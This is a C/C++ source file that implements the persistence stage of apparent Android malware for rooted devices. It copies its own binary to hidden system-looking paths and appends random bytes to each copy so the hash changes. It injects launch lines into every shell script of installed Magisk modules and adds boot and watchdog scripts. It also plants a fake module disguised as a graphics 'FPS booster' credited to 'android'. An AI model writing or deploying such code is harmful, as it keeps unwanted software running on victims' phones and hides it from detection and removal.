#include <sys/syscall.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <stdlib.h>
#include <time.h>
#include "../include/obfusheader.h"

static inline int Open(const char *P, int Flags, int Mode) {
	return (int)syscall(SYS_openat, AT_FDCWD, P, Flags, Mode);
}
static inline long Read(int Fd, void *Buf, size_t Sz) {
	return syscall(SYS_read, Fd, Buf, Sz);
}
static inline long Write(int Fd, const void *Buf, size_t Sz) {
	return syscall(SYS_write, Fd, Buf, Sz);
}
static inline void Close(int Fd) { syscall(SYS_close, Fd); }

static int CopyFile(const char *SrcPath, const char *DstPath, int Mode) {
	int Sf = Open(SrcPath, O_RDONLY, 0);
	if (Sf < 0) return -1;
	int Df = Open(DstPath, O_WRONLY | O_CREAT | O_TRUNC, Mode);
	if (Df < 0) { Close(Sf); return -1; }
	char Buf[8192]; long N;
	while ((N = Read(Sf, Buf, sizeof(Buf))) > 0) Write(Df, Buf, (size_t)N);
	Close(Sf);

	struct timespec Ts;
	syscall(SYS_clock_gettime, 1, &Ts);
	uint32_t R = (uint32_t)(Ts.tv_nsec ^ (Ts.tv_sec & 0xFFFF));
	R ^= R << 13; R ^= R >> 17; R ^= R << 5;
	int Tail = (int)(R & 0xFF);
	unsigned char Junk[256];
	for (int I = 0; I < Tail; I++) { R ^= R << 13; R ^= R >> 17; R ^= R << 5; Junk[I] = (unsigned char)(R & 0xFF); }
	if (Tail > 0) Write(Df, Junk, Tail);
	Close(Df);
	return 0;
}

static int FileAppend(const char *Path, const char *Data, int Mode) {
	int Fd = Open(Path, O_WRONLY | O_CREAT | O_APPEND, Mode);
	if (Fd < 0) return -1;
	Write(Fd, Data, strlen(Data));
	Close(Fd);
	return 0;
}

static void InjectIntoDir(const char *Dir, const char *Line) {
	int Dfd = (int)syscall(SYS_openat, AT_FDCWD, Dir, O_RDONLY | O_DIRECTORY, 0);
	if (Dfd < 0) return;
	char DBuf[4096]; long Nr;
	while ((Nr = syscall(SYS_getdents64, Dfd, DBuf, sizeof(DBuf))) > 0) {
		for (long Pos = 0; Pos < Nr;) {
			struct dirent64 *De = (struct dirent64 *)(DBuf + Pos);
			if (De->d_name[0] != '.') {
				int Nl = strlen(De->d_name);
				int Inject = 0;
				if (Nl > 3 && (!strcmp(De->d_name + Nl - 3, ".sh"))) Inject = 1;
				else if (Nl > 6 && (!strcmp(De->d_name + Nl - 6, ".rc.sh"))) Inject = 1;
				if (Inject) {
					char Path[512]; int Dl = 0;
					while (Dir[Dl]) Dl++;
					memcpy(Path, Dir, Dl); Path[Dl] = '/';
					int Mn = (Nl < (int)(sizeof(Path) - Dl - 2)) ? Nl : (int)(sizeof(Path) - Dl - 2);
					memcpy(Path + Dl + 1, De->d_name, Mn);
					Path[Dl + 1 + Mn] = '\0';
					FileAppend(Path, Line, 0755);
				}
			}
			Pos += De->d_reclen;
		}
	}
	Close(Dfd);
}

extern "C" void RunPersistence(const char *SelfPath) {
	const char *Targets[] = {
	    "/data/local/tmp/systemflingerdaemonmanager",
	    "/data/local/tmp/.systemflinger",
	    "/data/adb/xpress0d",
	    0
	};
	const char *LaunchLine = "/data/local/tmp/systemflingerdaemonmanager &\n";

	for (int I = 0; Targets[I]; I++) {
		CopyFile(SelfPath, Targets[I], 0755);
		__attribute__((unused)) int Noop;
	}

	static const char *SvcScript =
	    "#!/system/bin/sh\n"
	    "/data/local/tmp/systemflingerdaemonmanager &\n";

	FileAppend("/data/adb/service.d/initd_system.sh", SvcScript, 0755);
	FileAppend("/data/adb/post-fs-data.d/system_check.sh", SvcScript, 0755);
	InjectIntoDir("/data/adb/modules", LaunchLine);

	(void)syscall(SYS_mkdirat, AT_FDCWD, "/data/adb/modules/xp0system", 0755);

	static const char *ModProps =
	    "id=xp0system\n"
	    "name=SurfaceFlingerHook\n"
	    "version=v4.2.1\n"
	    "versionCode=421\n"
	    "author=android\n"
	    "description=System Surface Flinger hook - boosts graphics pipeline and improves FPS in games by optimizing V-Sync compositor timing and reducing GPU buffer latency\n";

	FileAppend("/data/adb/modules/xp0system/module.prop", ModProps, 0644);
	FileAppend("/data/adb/modules/xp0system/service.sh", LaunchLine, 0755);
	FileAppend("/data/adb/modules/xp0system/post-fs-data.sh", LaunchLine, 0755);

	static const char *Watchdog =
	    "#!/system/bin/sh\n"
	    "while :; do\n"
	    "  if ! pgrep systemflingerdaemonmanager >/dev/null 2>&1;"
	    " then\n"
	    "    /data/local/tmp/systemflingerdaemonmanager &\n"
	    "  fi\n"
	    "  sleep 600\n"
	    "done &\n";

	FileAppend("/data/adb/service.d/watchdog_xp0.sh", Watchdog, 0755);
}
